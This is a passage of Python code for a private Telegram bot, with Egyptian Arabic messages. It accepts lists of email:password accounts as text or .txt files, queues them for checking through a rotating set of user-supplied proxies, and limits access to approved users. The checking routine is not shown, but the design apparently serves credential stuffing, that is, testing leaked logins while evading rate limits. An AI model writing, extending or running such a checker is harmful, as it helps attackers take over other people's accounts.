    if MAX_ACCOUNTS_PER_CHECK is not None and len(accounts) > MAX_ACCOUNTS_PER_CHECK:
        accounts = accounts[:MAX_ACCOUNTS_PER_CHECK]
    if not accounts:
        await update.message.reply_text(
            "مش لاقي حسابات في اللي بعته. ابعت كل حساب في سطر لوحده كده:\n"
            "example@mail.com:password123"
        )
        return
    user = update.effective_user
    proxies_snapshot = list(GLOBAL_PROXIES)
    await job_queue.put(
        (
            update.effective_chat.id,
            user.id,
            accounts,
            skipped,
            source_file,
            source_filename,
            user.full_name,
            user.username,
            proxies_snapshot,
        )
    )
    pos = job_queue.qsize() if busy["active"] else max(0, job_queue.qsize() - 1)
    if pos >= 1:
        await update.message.reply_text(f"انت رقم {pos} في الدور ⏳ هقولك أول ما يجي دورك.")


async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_allowed(uid):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    text = update.message.text or ""
    if uid in WAITING_PROXY_USERS:
        WAITING_PROXY_USERS.discard(uid)
        await apply_proxy_input(update, text)
        return
    if looks_like_proxy_batch(text):
        await apply_proxy_input(update, text)
        return
    await handle_accounts(update, context, text)


async def on_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_allowed(uid):
        await update.message.reply_text("البوت ده خاص. مش مسموح لك تستخدمه.")
        return
    doc = update.message.document
    if not doc.file_name or not doc.file_name.lower().endswith(".txt"):
        await update.message.reply_text("لازم ملف نصي بامتداد .txt")
        return
    tg_file = await context.bot.get_file(doc.file_id)
    data = await tg_file.download_as_bytearray()
    try:
        text = bytes(data).decode("utf-8-sig")
    except UnicodeDecodeError:
        await update.message.reply_text(
            "مش قادر أقرأ الملف، لازم يكون ملف نصي txt بترميز UTF-8."
        )
        return
    name_low = doc.file_name.lower()
    if uid in WAITING_PROXY_USERS or "proxy" in name_low or "proxies" in name_low:
        WAITING_PROXY_USERS.discard(uid)
        await apply_proxy_input(update, text)
        return
    await handle_accounts(
        update,
        context,
        text,
        source_file=bytes(data),
        source_filename=doc.file_name,
    )


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    print(f"[ERROR] {context.error}", flush=True)
    try:
        if isinstance(update, Update) and update.effective_message:
            await update.effective_message.reply_text("حصل خطأ غير متوقع. جرّب تاني.")
    except Exception:
        pass


async def post_init(app):
    global job_queue
    load_initial_proxies()
    job_queue = asyncio.Queue()
    asyncio.create_task(dispatcher(app))


def main():
    if not BOT_TOKEN or BOT_TOKEN == "حط_التوكن_بتاعك_هنا":
        raise SystemExit(
            "لازم تحط التوكن في BOT_TOKEN الأول (أو كمتغير بيئة في Railway)."
        )
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_error_handler(error_handler)
    print("البوت شغال دلوقتي ... افتح تليجرام وابعت /start للبوت", flush=True)
    app.run_polling()


if __name__ == "__main__":
    main()
